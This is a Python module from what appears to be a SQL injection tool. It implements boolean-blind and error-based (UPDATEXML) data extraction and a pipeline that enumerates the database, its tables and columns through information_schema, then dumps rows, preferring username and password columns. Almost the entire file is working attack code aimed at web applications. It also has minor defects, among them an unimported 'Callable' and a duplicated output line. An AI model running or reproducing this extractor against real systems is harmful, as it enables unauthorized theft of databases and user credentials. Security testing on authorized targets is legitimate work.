import logging
import re
from abc import ABC, abstractmethod
from typing import Dict, Any, List

from vaccine.core.fingerprint import FingerPrint
from vaccine.core.comparator import comparator, Outcomes  
from vaccine.utils.exceptions import ErrorException
from vaccine.core.techniques.boolean import replace_parameter 

logger = logging.getLogger(__name__)


class BaseExtractor(ABC):
    """Abstract Base Class establishing the polymorphism contract for all extraction strategies."""
    
    def __init__(self, parsed_url: dict, send_fn, method: str, original_value: str, parameter_name: str, signature_payload: str):
        self.parsed_url = parsed_url
        self.send_fn = send_fn
        self.method = method.upper()
        self.original_value = original_value
        self.parameter_name = parameter_name
        self.signature_payload = signature_payload
        
        # Recover context data automatically from send_fn
        self.context_data = None
        if hasattr(send_fn, '__self__') and hasattr(send_fn.__self__, 'data'):
            self.context_data = send_fn.__self__.data

    def _replace_data_parameter(self, parameter_name: str, new_value: str) -> list[tuple[str, str]]:
        """Helper to swap a parameter value inside a POST body parameter tuple list."""
        data_list = self.context_data or []
        return [(k, new_value) if k == parameter_name else (k, v) for k, v in data_list]

    @abstractmethod
    def extract_data(self, sql_query: str) -> str:
        """Must return the complete string value resolved from the target database."""
        pass


class BlindExtractor(BaseExtractor):
    """Handles data exfiltration over Boolean-based Blind injection via dynamic Binary Searching."""
    
    def __init__(self, parsed_url: dict, send_fn, method: str, original_value: str, parameter_name: str, signature_payload: str, baseline_fp=None):
        super().__init__(parsed_url, send_fn, method, original_value, parameter_name, signature_payload)
        self.baseline_fp = baseline_fp
        
        if "1=1" in self.signature_payload:
            self.template = self.signature_payload.replace("1=1", "{condition}")
        else:
            boundary = "'" if "'" in self.signature_payload else '"' if '"' in self.signature_payload else ""
            self.template = f"{{value}}{boundary} AND {{condition}}-- -"

        if "{value}" not in self.template:
            self.template = self.template.replace(self.original_value, "{value}", 1)

    def _execute_probe(self, condition_string: str) -> bool:
        payload = self.template.format(value=self.original_value, condition=condition_string)
        
        if self.method == "POST":
            probe_request = self.parsed_url
            probe_data = self._replace_data_parameter(self.parameter_name, payload)
        else:
            probe_request = replace_parameter(self.parsed_url, self.parameter_name, payload)
            probe_data = None
        
        try:
            res = self.send_fn(probe_request, method=self.method, data=probe_data)
            res_fp = FingerPrint(res, original_value=self.original_value, injected_payload=payload)
            
            if self.baseline_fp is None:
                return "First name:" in getattr(res, "text", "") or "Surname:" in getattr(res, "text", "")
                
            comparison = comparator(res_fp, self.baseline_fp)
            return comparison.outcome == Outcomes.SAME  
        except ErrorException:
            return False

    def _extract_length(self, target_sql: str) -> int:
        """Senior Fix: Use Binary Search to instantly find data lengths up to 500 characters."""
        low = 1
        high = 500
        resolved_length = 0
        
        if self._execute_probe(f"(LENGTH(({target_sql}))=0)"):
            return 0
            
        while low <= high:
            mid = (low + high) // 2
            if self._execute_probe(f"(LENGTH(({target_sql}))>{mid})"):
                low = mid + 1
            else:
                high = mid - 1
                resolved_length = mid
                
        if resolved_length > 0 and self._execute_probe(f"(LENGTH(({target_sql}))={resolved_length})"):
            return resolved_length
        return low if self._execute_probe(f"(LENGTH(({target_sql}))={low})") else 0

    def extract_data(self, sql_query: str) -> str:
        length = self._extract_length(sql_query)
        if length == 0:
            return ""

        extracted_str = ""
        for pos in range(1, length + 1):
            low = 32
            high = 126
            char_ascii = 0
            
            while low <= high:
                mid = (low + high) // 2
                condition = f"(ASCII(SUBSTRING(({sql_query}),{pos},1))>{mid})"
                
                if self._execute_probe(condition):
                    low = mid + 1
                    char_ascii = low
                else:
                    high = mid - 1
                    
            if char_ascii > 0:
                extracted_str += chr(char_ascii)
                print(chr(char_ascii), end="", flush=True)
            else:
                break
        print() 
        return extracted_str


class ErrorExtractor(BaseExtractor):
    """Handles data exfiltration over Error-based SQL injection using updatexml extraction filters."""
    
    ERROR_PATTERNS = [
        re.compile(r"XPATH syntax error:\s*'([^']+)'"),
        re.compile(r"Duplicate entry '([\s\S]*?)1' for key")
    ]

    def __init__(self, parsed_url: dict, send_fn, method: str, original_value: str, parameter_name: str, signature_payload: str):
        super().__init__(parsed_url, send_fn, method, original_value, parameter_name, signature_payload)
        
        self.boundary = ""
        if "'" in self.signature_payload:
            self.boundary = "'"
        elif '"' in self.signature_payload:
            self.boundary = '"'

    def extract_data(self, sql_query: str) -> str:
        """Injects an updatexml error payload and parses text out of the response."""
        comment = " -- "
        payload = f"{self.original_value}{self.boundary} AND UPDATEXML(1, CONCAT(':', ({sql_query})), 1){comment}"
        
        if self.method == "POST":
            probe_request = self.parsed_url
            probe_data = self._replace_data_parameter(self.parameter_name, payload)
        else:
            probe_request = replace_parameter(self.parsed_url, self.parameter_name, payload)
            probe_data = None
        
        try:
            res = self.send_fn(probe_request, method=self.method, data=probe_data)
            response_text = getattr(res, "text", "") or getattr(res, "body", "") or str(res)
            
            for pattern in self.ERROR_PATTERNS:
                match = pattern.search(response_text)
                if match:
                    extracted_value = match.group(1)
                    if extracted_value.startswith(":"):
                        extracted_value = extracted_value[1:]
                    print(extracted_value)
                    return extracted_value
                
        except ErrorException as e:
            logger.debug(f"Error extraction exception tracking: {e}")
            
        return ""


class OrchestratedDumper:
    """Manages the master sequential multi-phase schema extraction loop using an explicit polymorphic extractor."""
    
    def __init__(self, extractor: BaseExtractor, parameter_name: str):
        self.extractor = extractor
        self.parameter_name = parameter_name

    def run(self) -> str:
        output_buffer = []
        print("\n[*] ===========================================")
        print("[*] STARTING ADVANCED DATA EXTRACTION PIPELINE")
        print("[*] ===========================================\n")

        print("[*] Enumerating active context target database...")
        db_sql = "SELECT database()"
        print("  [->] Target: ", end="", flush=True)
        current_db = self.extractor.extract_data(db_sql)
        
        if not current_db:
            print("[!] Extraction pipeline aborted: Failed to resolve database schema data indicators.")
            return "Extraction failed."
            
        output_buffer.append(f"Database Context: {current_db}")

        print(f"[*] Enumerating tables inside '{current_db}'...")
        tables = []
        table_row = 0
        while True:
            table_sql = f"SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT {table_row},1"
            print(f"  [->] Table name {table_row + 1}: ", end="", flush=True)
            table_name = self.extractor.extract_data(table_sql)
            
            if not table_name:
                break
                
            tables.append(table_name)
            table_row += 1

        for table in tables:
            if table.lower() in ["information_schema", "performance_schema", "mysql", "sys"]:
                continue
                
            print(f"\n[*] Analyzing structural column layout maps for table '{table}'...")
            output_buffer.append(f"\n--- Table: {table} ---")
            
            columns = []
            col_row = 0
            while True:
                col_sql = f"SELECT column_name FROM information_schema.columns WHERE table_schema=database() AND table_name='{table}' LIMIT {col_row},1"
                print(f"    [->] Column attribute {col_row + 1}: ", end="", flush=True)
                col_name = self.extractor.extract_data(col_sql)
                
                if not col_name:
                    break
                    
                columns.append(col_name)
                col_row += 1
                
            output_buffer.append(f"Columns: {', '.join(columns)}")

            print(f"[*] Phase 4: Dumping data entries out of '{table}'...")
            output_buffer.append("Data Entries:")
            
            target_cols = list(columns)
            output_buffer.append("Data Entries:")
            target_cols = list(columns)
            if "user" in target_cols and "password" in target_cols:
                target_cols = ["user", "password"]
            elif "username" in target_cols and "password" in target_cols:
                target_cols = ["username", "password"]
                
            data_row = 0
            while True:
                if len(target_cols) > 1:
                    concat_args = []
                    for i, col in enumerate(target_cols):
                        concat_args.append(col)
                        if i < len(target_cols) - 1:
                            concat_args.append("0x7c7c")
                    dump_sql = f"SELECT CONCAT({','.join(concat_args)}) FROM {table} LIMIT {data_row},1"
                else:
                    dump_sql = f"SELECT {target_cols[0]} FROM {table} LIMIT {data_row},1"
                
                print(f"    [=>] Row {data_row + 1}: ", end="", flush=True)
                record_dump = self.extractor.extract_data(dump_sql)
                
                if not record_dump:
                    if data_row == 0:
                        print("  [-] No records found.")
                        output_buffer.append("  (Empty Table)")
                    break
                    
                output_buffer.append(f"  Row {data_row + 1}: {record_dump}")
                data_row += 1
                
                if data_row >= 5:
                    break
                    
        return "\n".join(output_buffer)


def run_extractor(target_url: dict, parameter_name: str, method: str, send_fn: Callable, finding) -> str:
    """Polymorphic factory endpoint entry point with absolute dynamic baseline calculations."""
    try:
        method = method.upper()
        
        # Dynamically recover context data parameters directly out of the runner object
        context_data = None
        if hasattr(send_fn, 'self') and hasattr(send_fn.self, 'data'):
            context_data = send_fn.self.data
        elif hasattr(send_fn, '__self__') and hasattr(send_fn.__self__, 'data'):
            context_data = send_fn.__self__.data

        if method == "POST" and context_data:
            original_value = next((val for key, val in context_data if key == parameter_name), "") or ""
        else:
            query_list = target_url.get("query", [])
            original_value = next((val for key, val in query_list if key == parameter_name), "") or ""
        
        if finding.technique_name == "boolean":
            if finding.evidence and finding.evidence.true_vs_baseline:
                baseline_fp = finding.evidence.true_vs_baseline.baseline_fp
            else:
                baseline_res = send_fn(target_url, method=method, data=context_data)
                baseline_fp = FingerPrint(baseline_res, original_value=original_value, injected_payload="")
            
            extractor_strategy = BlindExtractor(
                parsed_url=target_url,
                send_fn=send_fn,
                method=method,
                original_value=original_value,
                parameter_name=parameter_name,
                signature_payload=finding.payloads.true_payload,
                baseline_fp=baseline_fp
            )
            
        elif finding.technique_name == "error":
            if hasattr(finding.payloads, "true_payload"):
                winning_payload = finding.payloads.true_payload
            elif isinstance(finding.payloads, list) and len(finding.payloads) > 0:
                winning_payload = finding.payloads[0]
            else:
                winning_payload = str(finding.payloads)
            
            extractor_strategy = ErrorExtractor(
                parsed_url=target_url,
                send_fn=send_fn,
                method=method,
                original_value=original_value,
                parameter_name=parameter_name,
                signature_payload=winning_payload
            )
            
            test_db = extractor_strategy.extract_data("SELECT database()")
            if not test_db:
                print("[!] Target system suppresses verbose errors. Swapping strategy to Blind Fallback...")
                
                boundary = "'" if "'" in winning_payload else '"' if '"' in winning_payload else ""
                true_anchor_payload = f"{original_value}{boundary} AND 1=1-- -"
                
                if method == "POST":
                    builder_url = target_url
                    builder_data = [(k, true_anchor_payload) if k == parameter_name else (k, v) for k, v in (context_data or [])]
                else:
                    builder_url = replace_parameter(target_url, parameter_name, true_anchor_payload)
                    builder_data = None
                
                baseline_res = send_fn(builder_url, method=method, data=builder_data)
                
                baseline_fp = FingerPrint(
                    baseline_res,
                    original_value=original_value,
                    injected_payload=true_anchor_payload
                )
                
                extractor_strategy = BlindExtractor(
                    parsed_url=target_url,
                    send_fn=send_fn,
                    method=method,
                    original_value=original_value,
                    parameter_name=parameter_name,
                    signature_payload=true_anchor_payload,
                    baseline_fp=baseline_fp
                )
        else:
            print(f"[!] Target extraction strategy does not explicitly support: {finding.technique_name}")
            return ""
            
        dumper = OrchestratedDumper(extractor=extractor_strategy, parameter_name=parameter_name)
        return dumper.run()
        
    except Exception as e:
        logger.exception("Extraction failure tracking error boundary state exception.")
        print(f"[!] Error building active polymorphic extraction pipeline context: {e}")
        return ""